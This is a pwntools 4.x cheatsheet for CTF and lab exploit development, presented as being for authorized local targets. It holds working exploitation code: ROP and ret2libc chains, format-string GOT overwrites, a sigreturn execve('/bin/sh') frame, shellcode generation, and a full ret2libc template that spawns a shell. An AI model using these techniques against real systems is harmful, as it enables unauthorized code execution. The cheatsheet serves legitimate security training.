# pwntools 4.x cheatsheet

For authorized local CTF targets and explicitly authorized lab services. All tube payloads and received data are `bytes`, not `str`.

```python
from pwn import *
```

## Context, architecture, and logging

```python
elf = context.binary = ELF('./vuln', checksec=False)  # also sets arch/bits/endian

context.clear(arch='amd64', os='linux', endian='little')
context.bits = 64                 # normally inferred from context.binary
context.log_level = 'info'        # error, warning, info, debug
context.timeout = 2               # default tube timeout in seconds

log.info(f'entry: {elf.entry:#x}')
log.success(f'libc base: {libc.address:#x}')
log.debug(f'sending {len(payload)} bytes')
```

| Setting | Common values / effect |
|---|---|
| `context.arch` | `'amd64'`, `'i386'`; controls registers, assembly, ROP, and default packing width |
| `context.bits` | `64` or `32`; normally set by `context.binary` |
| `context.endian` | `'little'` or `'big'`; controls integer packing and unpacking |
| `context.os` | `'linux'` for these labs |
| `context.log_level` | Set to `'debug'` to show tube traffic; avoid logging secrets outside labs |
| `context.terminal` | Terminal command used by GDB helpers, e.g. `['tmux', 'splitw', '-h']` |

Set explicit architecture when there is no ELF. Prefer `p64`/`u64` or `word_size=64` in scripts that must not depend on ambient context.

## Starting targets

```python
# Local process; argv[0] is the executable path.
io = process([elf.path])
io = process([elf.path, 'argument1'], cwd='/tmp', env={**os.environ, 'FOO': 'bar'})

# Force a supplied libc for a compatible local lab binary/loader.
io = process([elf.path], env={**os.environ, 'LD_PRELOAD': libc.path})

# Explicitly authorized TCP lab service.
io = remote('127.0.0.1', 31337)
io = remote('localhost', 31337, ssl=True)  # only if the lab serves TLS
```

Use `import os` when constructing `env` as above. `process(..., aslr=False)` requests ASLR disablement for the child; `aslr=True` leaves it enabled. Do not confuse this switch with the remote system's ASLR state.

### GDB

```python
# Start a local process under GDB through gdbserver.
io = gdb.debug([elf.path], gdbscript='''
set pagination off
break main
continue
''')

# Alternatively, start normally and attach a separate debugger.
io = process([elf.path])
gdb.attach(io, exe=elf.path, gdbscript='''
set pagination off
break main
continue
''')
```

- `gdb.debug(...)` **creates** the debugged process and returns its tube; use it in `start()` when `args.GDB` is set.
- `gdb.attach(io, ...)` **attaches** to an existing process; `io` remains the original tube. It is not a replacement for `remote()`.
- Both require working local GDB/ptrace permissions and a usable terminal. `gdb.attach` may stop the target while GDB starts; add breakpoints before `continue`.

## Tube I/O

| Operation | Behavior |
|---|---|
| `io.send(data)` | Send bytes exactly; no newline added |
| `io.sendline(data)` | Send bytes plus `b'\n'` |
| `io.sendafter(delim, data)` | Receive through `delim`, then send |
| `io.sendlineafter(delim, data)` | Receive through `delim`, then send a line |
| `io.recv(n=4096, timeout=...)` | Receive up to `n` bytes |
| `io.recvn(n)` | Receive exactly `n` bytes; EOF before completion raises `EOFError` |
| `io.recvuntil(delim, drop=False)` | Receive through delimiter; `drop=True` removes it |
| `io.recvline(keepends=True)` | Receive one line; set `keepends=False` to strip the ending |
| `io.recvlines(n)` | Receive `n` lines as a list |
| `io.recvregex(regex)` | Receive through a byte-regex match |
| `io.recvrepeat(timeout=...)` | Receive until no more data arrives before the timeout |
| `io.recvall()` | Receive until EOF, then close the tube |
| `io.clean(timeout=0.05)` | Drain and return currently available output |
| `io.unrecv(data)` | Put bytes back at the front of the receive buffer |
| `io.interactive()` | Connect the tube to the terminal for a shell or flag |
| `io.close()` | Close the tube |

```python
io.sendlineafter(b'name: ', b'pwner')
banner = io.recvuntil(b'choice: ')
line = io.recvline(keepends=False)
raw8 = io.recvn(8)
io.timeout = 0.5
```

`sendafter`/`sendlineafter` consume the prompt. Synchronize on the actual protocol rather than sleeping. Avoid `sendline` for line-oriented input when the payload itself contains a newline byte; use `send` if the target expects an exact length instead.

### Parsing leaks and numbers

```python
# Decimal or 0x-prefixed text.
value = int(io.recvline().strip(), 0)

# Fixed-width little-endian pointer.
address = u64(io.recvn(8))

# Common six-byte x86-64 userspace pointer leak; zero-extend explicitly.
address = u64(io.recvn(6).ljust(8, b'\x00'))

# Hex helpers.
blob = unhex('414243')       # b'ABC'
text = enhex(blob)            # '414243'
```

Do not decode binary pointers as UTF-8. Do not use `int.from_bytes` on a textual hex leak; parse textual leaks with `int(..., 16)` and fixed binary leaks with `u32`/`u64`.

## Packing and layout

| Function | Result |
|---|---|
| `p8/p16/p32/p64(n)` | Integer packed to exactly 1/2/4/8 bytes using context endianness |
| `u8/u16/u32/u64(data)` | Exact-width bytes unpacked to an integer |
| `pack(n, word_size=64, endianness='little', sign=False)` | Configurable integer packing |
| `unpack(data, word_size=64, endianness='little', sign=False)` | Configurable integer unpacking |
| `flat(*values)` | Recursively pack integers and concatenate byte strings |
| `fit(mapping, filler=cyclic)` | Offset-addressed layout using a cyclic filler by default |
| `xor(data, key)` | XOR bytes with a byte/integer key (returns bytes) |

```python
payload = flat(
    b'A' * 16,
    0xdeadbeef,                 # packed at context.word_size
    p64(0x401234),              # always eight bytes
)

# Dictionary keys are byte offsets, not list indices.
payload = flat({
    0:  b'header',
    16: p64(elf.sym.win),
}, filler=b'A', length=64)

# fit is convenient when unmatched space should be a cyclic pattern.
payload = fit({40: p64(elf.sym.win)})
```

`flat` uses a de Bruijn filler by default; specify `filler=b'A'` when deterministic padding matters. Overlapping explicit pieces or negative offsets are errors. Integers use context width unless pre-packed.

## Cyclic patterns

```python
pattern = cyclic(512, n=8)       # n = unique substring size in bytes
io.send(pattern)

offset = cyclic_find(p64(0x6261616261616162), n=8)
# Also accepts an integer, but bytes make crash-byte semantics explicit.
offset = cyclic_find(core.read(core.rsp, 8), n=8)
```

Use `n=4` for classic i386 and normally `n=8` for amd64. For a saved return-address overwrite, read the would-be return address from the stack at the crash; `core.rip` may instead be a `ret` gadget or a noncanonical fault address.

## ELF symbols, GOT/PLT, and bases

```python
elf  = ELF('./vuln', checksec=False)
libc = ELF('./libc.so.6', checksec=False)

main      = elf.sym.main          # or elf.sym['main']
win       = elf.sym['win']
puts_got  = elf.got.puts
puts_plt  = elf.plt.puts
bss       = elf.bss()             # .bss address; elf.bss(0x100) adds an offset
entry     = elf.entry

# Static file-backed reads and disassembly use virtual addresses.
code = elf.read(elf.sym.main, 32)
print(elf.disasm(elf.sym.main, 32))
print(elf.checksec())
```

| Object | Meaning |
|---|---|
| `elf.sym[name]` | Defined symbol's virtual address |
| `elf.got[name]` | GOT slot for an imported symbol |
| `elf.plt[name]` | PLT stub for an imported symbol; only present imports are available |
| `elf.search(data)` | Generator of virtual addresses containing `data`; use `next(...)` |
| `elf.bss(offset=0)` | Writable `.bss` virtual address plus offset |
| `elf.address` | Load base used to relocate addresses exposed by the ELF object |

### PIE and libc rebasing

```python
# After leaking a PIE symbol whose original value was elf.sym.main:
pie_base = leaked_main - elf.sym.main
elf.address = pie_base

# Calculate libc base before mutating libc.address.
libc.address = 0
libc.address = leaked_puts - libc.sym.puts
system = libc.sym.system
bin_sh = next(libc.search(b'/bin/sh\x00'))
```

For PIE/shared objects, unrelocated symbol values are offsets from the load base. Set `address` **before** constructing ROP chains or resolving `/bin/sh`. Non-PIE executable symbols already contain their fixed virtual addresses; setting `elf.address` is unnecessary.

For a local running process, `io.libs()` maps loaded library paths to runtime bases. It is useful for validation, but remote exploits normally derive the base from a leak:

```python
base = io.libs()[libc.path]  # local process; path keys must match exactly
```

## ROP

```python
rop = ROP(elf)                    # ROP([elf, libc]) searches several objects
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])
ret = rop.find_gadget(['ret'])
assert pop_rdi is not None and ret is not None

rop.call(elf.sym.puts, [elf.got.puts])
rop.raw(elf.sym.main)             # return to main after the leak
chain = rop.chain()
print(rop.dump())

payload = flat({72: [ret.address, chain]}, filler=b'A')
```

| API | Use |
|---|---|
| `ROP(elf)` / `ROP([elf, libc])` | Discover and cache gadgets |
| `rop.find_gadget(['pop rdi', 'ret'])` | Exact gadget sequence; returns a gadget or `None` |
| `gadget.address` | Runtime-adjusted gadget address |
| `rop.call(func, [arg1, arg2])` | Build an ABI-aware function call |
| `rop.raw(address_or_bytes)` | Append a raw chain item |
| `rop.chain()` | Return the chain as bytes |
| `rop.dump()` | Human-readable chain listing |

Build `ROP(libc)` **after** setting `libc.address`. On amd64, `rop.call` supplies register arguments according to the ABI; a standalone `ret` is often inserted for 16-byte stack alignment before `system`. Verify alignment against the actual crash and libc rather than adding gadgets blindly.

```python
# Stage 2 example, after libc.address has been recovered.
rop = ROP(libc)
ret = rop.find_gadget(['ret']).address
bin_sh = next(libc.search(b'/bin/sh\x00'))
rop.call(libc.sym.system, [bin_sh])
stage2 = flat(ret, rop.chain())
```

## Format strings

### Direct payload generation

```python
# offset = argument index at which the beginning of our input is consumed.
# numbwritten = bytes printed before this payload's writes begin.
payload = fmtstr_payload(
    offset=6,
    writes={elf.got.exit: elf.sym.win},
    numbwritten=0,
    write_size='short',           # 'byte', 'short', or 'int'
)
io.send(payload)
```

`writes` maps each destination address to the integer value to write. `write_size` selects `%hhn`, `%hn`, or `%n`; smaller writes usually reduce output volume but require more directives. The offset and `numbwritten` are target/protocol specific. Account for bytes printed by the program before the vulnerable `printf`.

### Automated offset/write discovery

```python
# Fresh local process per probe; recvall is appropriate because the process exits.
def execute_fmt(payload):
    p = process([elf.path])
    p.sendline(payload)
    return p.recvall()

fmt = FmtStr(execute_fmt)
log.info(f'format offset: {fmt.offset}')
fmt.execute_writes({elf.got.exit: elf.sym.win})
```

`FmtStr` invokes the oracle repeatedly. Its callback must return all output needed for each probe, and ASLR/state must remain compatible across probes. For a persistent process, return output through a unique marker instead of `recvall()`.

## Sigreturn-oriented programming

```python
context.clear(arch='amd64', os='linux')
rop = ROP(libc)
pop_rax = rop.find_gadget(['pop rax', 'ret']).address
syscall_ret = rop.find_gadget(['syscall', 'ret']).address
bin_sh = next(libc.search(b'/bin/sh\x00'))
writable_stack = libc.bss(0x800)  # example only: use a valid writable target address

frame = SigreturnFrame()
frame.rax = constants.SYS_execve
frame.rdi = bin_sh
frame.rsi = 0
frame.rdx = 0
frame.rip = syscall_ret
frame.rsp = writable_stack

# Returning from read with rax == SYS_rt_sigreturn is another common trigger.
chain = flat(pop_rax, constants.SYS_rt_sigreturn, syscall_ret, bytes(frame))
```

`SigreturnFrame()` follows the current context. `bytes(frame)` is the architecture-specific kernel frame placed immediately after the sigreturn syscall gadget. The example registers are amd64; i386 uses different registers and sigreturn conventions.

## Assembly and shellcraft

```python
context.clear(arch='amd64', os='linux')

sc = asm(shellcraft.sh())          # shellcraft emits assembly; asm returns bytes
sc = asm('''
    mov rax, 60
    xor rdi, rdi
    syscall
''')
print(disasm(sc))

# Other generated snippets compose before assembly.
sc = asm(shellcraft.cat('flag.txt') + shellcraft.exit(0))
```

Assembly uses the current context and local binutils. Inspect `shellcraft.sh()` itself when you need the generated assembly source. Shellcode is appropriate only when the target executes injected bytes; NX-enabled ret2libc/ROP payloads do not.

## Core files and crash triage

```python
core = Corefile('./core')
log.info(f'RIP={core.rip:#x} RSP={core.rsp:#x}')
log.info(f'fault={core.fault_addr:#x} signal={core.signal}')

stack_qword = core.read(core.rsp, 8)
offset = cyclic_find(stack_qword, n=8)
print(core.registers)
print(core.mappings)
libc_base = core.libs[libc.path]  # path key must match the core mapping
```

```python
# If core generation is configured, process can locate the core after a crash.
io = process([elf.path])
io.sendline(cyclic(512, n=8))
io.wait()
core = io.corefile
```

Core creation depends on `ulimit -c`, the system `core_pattern`, permissions, and the distro's crash handler. Use the recorded bytes and mappings, not just the reported RIP, to identify a saved-return-address offset.

## DynELF and MemLeak

```python
@MemLeak
def leak(address):
    # Protocol for an authorized lab's arbitrary 8-byte read primitive.
    io.sendlineafter(b'address: ', hex(address).encode())
    return io.recvn(8)

resolver = DynELF(leak, pointer=leaked_puts)
system = resolver.lookup('system', 'libc')
libc_base = resolver.lookup(None, 'libc')

# MemLeak also caches and decodes without repeating identical reads.
raw = leak.n(leaked_puts, 16)
c_string = leak.s(leaked_string_pointer)
word = leak.u64(leaked_pointer_address)
```

The callback receives a numeric address and returns bytes read from that address. `DynELF` needs a valid pointer into the target module and parses dynamic-linking structures through the leak; it does not magically defeat a target without a memory-read primitive. Reuse one `MemLeak` wrapper to benefit from caching.

## SSH process transport

For an authorized SSH-accessible CTF VM:

```python
s = ssh(host='127.0.0.1', port=22, user='ctf', keyfile='~/.ssh/id_ed25519')
io = s.process(['/home/ctf/vuln', 'arg1'], env={'FOO': 'bar'})
io.sendline(b'data')
s.close()
```

`s.process(...)` returns a tube, so the same `sendlineafter`, `recvuntil`, ROP payload, and `interactive` code works. Upload/download helpers include `s.upload_file(local, remote)` and `s.download_file(remote, local)`. Prefer keys over embedding passwords.

## Lifecycle and failure handling

| API | Meaning |
|---|---|
| `io.pid` | Local process PID |
| `io.poll()` | `None` while running; otherwise local exit status/signal result |
| `io.wait()` | Wait for local process termination |
| `io.kill()` | Kill a local process |
| `io.shutdown('send')` | Half-close the sending side when supported |
| `io.connected()` | Whether the tube remains connected |
| `io.close()` | Close resources; use in cleanup paths |

```python
try:
    io = start()
    exploit(io)
    io.interactive()
finally:
    io.close()
```

Catch `EOFError` when a target crash or closed connection is an expected exploit-development signal; do not hide it behind an empty retry loop. Use `log.debug(repr(data))` to reveal NULs, newlines, and truncated reads.

## Complete ret2libc template

This concrete template assumes the lab binary prints `name: `, then `puts: 0x...` after the name, and finally accepts a line at `payload: `. The saved return address is at byte offset 72. Change those three protocol facts to match the lab; the startup, rebasing, ROP, and lifecycle code are complete.

```python
#!/usr/bin/env python3
from pwn import *

elf = context.binary = ELF('./vuln', checksec=False)
libc = ELF(args.LIBC or './libc.so.6', checksec=False)

HOST = args.HOST or '127.0.0.1'
PORT = int(args.PORT or 31337)
OFFSET = 72

context.log_level = 'debug' if args.DEBUG else 'info'


def start():
    if args.HOST or args.PORT:
        if args.GDB:
            raise ValueError('GDB is local-only; do not combine GDB with HOST/PORT')
        return remote(HOST, PORT)
    if args.GDB:
        return gdb.debug([elf.path], gdbscript='''
            set pagination off
            break main
            continue
        ''')
    return process([elf.path])


def exploit(io):
    io.sendlineafter(b'name: ', b'pwner')
    io.recvuntil(b'puts: 0x')
    leaked_puts = int(io.recvline().strip(), 16)

    libc.address = leaked_puts - libc.sym.puts
    log.success(f'puts:  {leaked_puts:#x}')
    log.success(f'libc:  {libc.address:#x}')

    rop = ROP(libc)
    ret = rop.find_gadget(['ret']).address
    bin_sh = next(libc.search(b'/bin/sh\x00'))
    rop.call(libc.sym.system, [bin_sh])

    payload = flat({OFFSET: [ret, rop.chain()]}, filler=b'A')
    io.sendlineafter(b'payload: ', payload)


io = start()
try:
    exploit(io)
    io.interactive()
finally:
    io.close()
```

```bash
# Local, using ./libc.so.6
python3 exploit.py

# Local debugger
python3 exploit.py GDB

# Explicitly authorized lab service and matching libc
python3 exploit.py HOST=127.0.0.1 PORT=31337 LIBC=./libc.so.6

# Tube traffic
python3 exploit.py DEBUG
```

Use the exact libc corresponding to the target. A libc file alone does not make an incompatible remote loader/libc pair match; verify leaks and offsets against the lab's supplied runtime.
